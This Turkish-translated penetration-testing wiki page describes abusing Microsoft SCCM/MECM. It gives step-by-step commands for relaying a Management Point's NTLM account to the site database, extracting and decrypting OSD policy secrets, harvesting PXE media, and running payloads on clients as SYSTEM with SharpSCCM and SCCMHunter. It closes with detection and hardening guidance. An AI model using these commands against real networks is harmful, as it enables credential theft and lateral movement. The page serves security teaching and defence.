# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>SCCM / MECM suistimali: İlke sırları ve istemci üzerinde kod yürütme

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>Kısaca
Bir **System Center Configuration Manager (SCCM) Management Point (MP)** 'i SMB/RPC üzerinden kimlik doğrulamaya zorlayıp bu NTLM makine hesabını **site veritabanına (MSSQL)** **aktararak** `smsdbrole_MP` / `smsdbrole_MPUserSvc` izinlerini elde edersiniz.  Bu roller, **İşletim Sistemi Dağıtımı (OSD)** ilke blob'larını (Ağ Erişim Hesabı kimlik bilgileri, Görev Dizisi değişkenleri vb.) açığa çıkaran bir dizi saklı yordamı çağırmanıza olanak tanır.  Blob'lar onaltılık biçimde kodlanmış/şifrelenmiştir; ancak **PXEthief** ile kodları çözülebilir ve şifreleri açılarak düz metin sırlar elde edilebilir.<sup>[[2]](#references)</sup>

Üst düzey saldırı zinciri:
1. MP'yi ve site DB'sini keşfet ↦ kimlik doğrulaması gerektirmeyen HTTP uç noktası `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`başlat.
3. **PetitPotam**, PrinterBug, DFSCoerce vb. kullanarak MP'yi zorla.
4. SOCKS proxy üzerinden `mssqlclient.py -windows-auth` ile aktarılan **<DOMAIN>\\<MP-host>$** hesabı olarak bağlan.
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (veya `MP_GetPolicyBodyAfterAuthorization`)
6. `0xFFFE` BOM'unu kaldır, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

`OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` vb. sırlar, PXE'ye veya istemcilere dokunmadan elde edilir.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Kimlik doğrulaması gerektirmeyen MP uç noktalarını listeleme
MP ISAPI uzantısı **GetAuth.dll** , kimlik doğrulaması gerektirmeyen (site yalnızca PKI kullanmıyorsa) çeşitli parametreler sunar:<sup>[[1]](#references)</sup>

| Parametre | Amaç |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Site imzalama sertifikasının ortak anahtarını ve *x86* / *x64* **All Unknown Computers** cihazlarının GUID'lerini döndürür. |
| `MPLIST` | Sitedeki tüm Management-Point'leri listeler. |
| `SITESIGNCERT` | Birincil Site imzalama sertifikasını döndürür (LDAP olmadan site sunucusunu belirleyin). |

Daha sonraki DB sorgularında **clientID** olarak kullanılacak GUID'leri alın:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. MP makine hesabını MSSQL'e aktarın
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Zorlama gerçekleştiğinde şuna benzer bir şey görmelisiniz:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Saklı yordamları kullanarak OSD ilkelerini belirleyin
SOCKS proxy'si üzerinden bağlanın (varsayılan bağlantı noktası 1080):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
**CM_<SiteCode>** DB'ye geçin (3 basamaklı site kodunu kullanın, ör. `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Bilinmeyen bilgisayar GUID'lerini bulma (isteğe bağlı)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Atanmış ilkeleri listeleme
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Her satırda `PolicyAssignmentID`, `Body` (hex), `PolicyID`, `PolicyVersion` bulunur.

Şu ilkelere odaklanın:
* **NAAConfig**  – Ağ Erişimi Hesabı kimlik bilgileri
* **TS_Sequence** – Görev Dizisi değişkenleri (OSDJoinAccount/Password)
* **CollectionSettings** – Çalıştırma hesabı bilgileri içerebilir

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Tam gövdeyi alma
Elinizde zaten `PolicyID` ve `PolicyVersion` varsa, aşağıdakini kullanarak clientID gereksinimini atlayabilirsiniz:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> ÖNEMLİ: SSMS'de “Alınan Maksimum Karakter Sayısı”nı artırın (>65535); aksi takdirde blob kesilir.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Blob'u çözme ve şifresini açma
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Kurtarılan sır örneği:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. İlgili SQL rolleri ve yordamları
Relay sonrasında oturum açma şu rollere eşlenir:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Bu roller onlarca EXEC izni sunar; bu saldırıda kullanılan başlıca izinler şunlardır:

| Saklı Yordam | Amaç |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Bir `clientID`'ye uygulanan ilkeleri listeler. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | İlke gövdesinin tamamını döndürür. |
| `MP_GetListOfMPsInSiteOSD` | `MPKEYINFORMATIONMEDIA` yolu tarafından döndürülür. |

Listenin tamamını şu komutla inceleyebilirsiniz:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. PXE önyükleme medyası toplama (SharpPXE)
* **UDP/4011 üzerinden PXE yanıtı**: PXE için yapılandırılmış bir Dağıtım Noktasına PXE önyükleme isteği gönderin. proxyDHCP yanıtı, `SMSBoot\\x64\\pxe\\variables.dat` (şifrelenmiş yapılandırma) ve `SMSBoot\\x64\\pxe\\boot.bcd` gibi önyükleme yollarını ve isteğe bağlı bir şifrelenmiş anahtar blob’unu ortaya çıkarır.<sup>[[4]](#references)</sup>
* **TFTP üzerinden önyükleme bileşenlerini alma**: Döndürülen yolları kullanarak `variables.dat` dosyasını TFTP üzerinden (kimlik doğrulamasız) indirin. Dosya küçüktür (birkaç KB) ve şifrelenmiş medya değişkenlerini içerir.
* **Şifreyi çözme veya kırma**:
  - Yanıt şifre çözme anahtarını içeriyorsa, `variables.dat` dosyasının şifresini doğrudan çözmek için anahtarı **SharpPXE** 'ye verin.
  - Anahtar sağlanmamışsa (PXE medyası özel bir parolayla korunuyorsa), SharpPXE çevrimdışı kırma için **Hashcat uyumlu** bir `$sccm$aes128$...` özeti üretir. Parolayı kurtardıktan sonra dosyanın şifresini çözün.
* **Şifresi çözülmüş XML'i ayrıştırma**: Düz metin değişkenler, SCCM dağıtım meta verilerini (**Yönetim Noktası URL'si**, **Site Kodu**, medya GUID'leri ve diğer tanımlayıcılar) içerir. SharpPXE bunları ayrıştırır ve sonraki kötüye kullanım için GUID/PFX/site parametreleri önceden doldurulmuş, çalıştırmaya hazır bir **SharpSCCM** komutu yazdırır.
* **Gereksinimler**: Yalnızca PXE dinleyicisine (UDP/4011) ve TFTP'ye ağ erişimi gerekir; yerel yönetici ayrıcalıkları gerekmez.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Yanal hareket için SCCM istemci yürütmesi

Bu, kimlik doğrulamasız bir SCCM güvenlik açığı değil, **meşru dağıtım yetkisinin kötüye kullanılmasıdır**: operatörün uygulama dağıtabilen veya istemci betikleri oluşturup onaylayabilen bir role (ya da bu haklara sahip bir bileşeni/hesabı kontrol etme yetkisine) zaten sahip olması gerekir. Ortaya çıkan yürütme, oturum açmış kullanıcı veya `SYSTEM` olarak çalışabilir; bu da ele geçirilmiş bir SCCM kontrol düzlemini yanal hareket için etkisi yüksek bir araç hâline getirir.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>SCCMHunter ile istemci betikleri

[SCCMHunter](https://github.com/garrettfoster13/sccmhunter) ile site sunucusuna bağlandıktan sonra hedefi SCCM kaynak kimliğine göre bulun, bağlamına geçin ve bir PowerShell betiği gönderin. Araç, geçici SCCM betiğini oluşturabilir, onaylayabilir, çalıştırabilir, sonucunu alabilir ve kaldırabilir; yazarın kendi betiğini onaylamasını yasaklayan sitelerde ayrı onay kimlik bilgileri gerekir.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

İstemci tarafındaki olağan süreç soy ağacı `CcmExec.exe -> PowerShell.exe` şeklindedir. Betik `$env:USERPROFILE` üzerinden yazıyor ve sonuç `C:\Windows\System32\config\systemprofile` altında oluşuyorsa, seçilen yürütme bağlamı `SYSTEM`'dir.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>SharpSCCM ile uygulama dağıtımı

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM), bir cihaz için geçici bir uygulama/dağıtım oluşturabilir ve bir komutu, yerel yolu veya UNC yolunu çalıştırabilir. `-s`, `SYSTEM` bağlamını seçer; bu seçenek olmadan `exec`, varsayılan olarak oturum açmış kullanıcıyı kullanır. Yol, seçilen hedef/bağlam tarafından önceden erişilebilir olmalıdır.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

Uygulama yürütmenin süreç soy ağacı, istemci betiği özelliğindekinden farklıdır. `CcmExec.exe` ilkeleri alır ve eşzamansız bir yerel WMI isteği göndermek için `CITaskMgr.dll`'yi kullanır; SCCM sağlayıcısını barındıran ve zaten çalışan `WmiPrvSE.exe` ise süreç oluşturma işlemini gerçekleştirir. Bu nedenle yalnızca `CcmExec.exe -> PowerShell.exe` ile sınırlı bir algılayıcı, uygulama dağıtımı yoluyla yürütmeyi kaçırır.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

İstek; `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` ve `SessionId` alanlarını taşır. `AppProvider.dll` bu girdileri okur, dağıtım synclet'ini çözümler ve `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser` noktasına ulaşır; ardından `ccmcore.dll` içindeki SCCM sarmalayıcısı süreci oluşturur. Bu, yükün üst süreci olarak `CcmExec.exe` yerine neden `WmiPrvSE.exe`'nin kaydedildiğini açıklar.<sup>[[7]](#references)</sup>

> **Tersine mühendislik ipucu:** 64 bitlik bir COM çağrısı şu şekilde ayrıştırılmışsa: `(**(code **)(*services + 0xc8))(services, ...)`, bayt cinsinden ofseti işaretçi boyutuna bölün: `0xc8 / 8 = 25`. `IWbemServices` içindeki 25. yuvanın eşleştirilmesi, `ExecMethodAsync` işlevini gösterir; bu işlev hemen geri dönerken WMI isteği sağlayıcıya iletir.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Avcılık uygulaması ve paket yürütmesi

Yalnızca üst süreç adlarına güvenmek yerine **modül yüklemelerini süreç oluşturma olaylarıyla ilişkilendirin**. Sysmon Görüntü Yükleme telemetrisi etkin durumdayken, `WmiPrvSE.exe` örnekleri arasında `C:\Windows\CCM\AppProvider.dll` yükleyenleri bulun ve bu süreçlerin `ProcessGuid` değerlerini, `ParentProcessGuid` değeri eşleşen sonraki süreç oluşturma olaylarıyla birleştirin. Uç noktalar genelinde alt süreç görüntüsünü ve komut satırını gruplandırın: yalnızca birkaç istemcide görülen bir yükü, yaygın bir dağıtım başlatıcısına kıyasla önceliklendirmek gerekir. Nadirlik bir sezgisel yöntemdir, kanıt değildir—meşru, tek seferlik dağıtımlar olabilir ve bir saldırgan geniş çaplı dağıtım yapabilir.<sup>[[7]](#references)</sup>

Temel çizgiyi oluştururken şu kör noktaları hesaba katın:<sup>[[7]](#references)</sup>

- Bir x86 uygulaması, doğrudan uygulama alt süreci yerine `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` oluşturabilir.
- Bir **paket** dağıtımı `WmiPrvSE.exe`'yi tamamen atlayabilir: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Bir uygulama dağıtımı, kasıtlı olarak PowerShell'i başlatıp `WmiPrvSE.exe -> PowerShell.exe` oluşturabilir; PowerShell Betik Bloğu Günlüğü (olay kimliği `4104`), betik içeriğini kurtarmak için hâlâ yararlıdır.

İstemcilerde, uygulama yükleme/kaldırma uygulama ayrıntıları için `C:\Windows\CCM\Logs\AppEnforce.log` dosyasını toplayın. `execmgr.log` ise paketleri ve görev dizilerini kaydeder; bu nedenle uygulama ve paket dağıtım yollarını birlikte avlarken her iki günlüğü de içeri alın.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Tespit ve Güçlendirme
1. **MP oturum açma işlemlerini izleyin** – bir MP bilgisayar hesabı kendi ana makinesine ait olmayan bir IP'den oturum açıyorsa ≈ aktarım.<sup>[[1]](#references)</sup>
2. Site veritabanında **Kimlik Doğrulaması için Genişletilmiş Koruma'yı (EPA)** etkinleştirin (`PREVENT-14`).
3. Kullanılmayan NTLM'yi devre dışı bırakın, SMB imzalamayı zorunlu kılın, RPC'yi kısıtlayın (
    `PetitPotam`/`PrinterBug`'a karşı kullanılanlarla aynı azaltıcı önlemler).
4. MP ↔ DB iletişimini IPSec / karşılıklı TLS ile güçlendirin.
5. **PXE erişimini sınırlandırın** – UDP/4011 ve TFTP'yi güvenilir VLAN'larla sınırlandırın, PXE parolalarını zorunlu kılın ve `SMSBoot\\*\\pxe\\variables.dat` TFTP indirmeleri için uyarı verin.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Ayrıca bkz.
* NTLM aktarımının temelleri:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* MSSQL kötüye kullanımı ve istismar sonrası:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar
- [1] [Yöneticinizle Görüşmek İstiyorum: Yönetim Noktası Aktarımlarıyla Sırları Çalmak](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 ve ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [SCCM Uygulama Yürütmesini Ortaya Çıkarma](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [IWbemServices::ExecMethodAsync yöntemi](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Günlük dosyası başvurusu - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
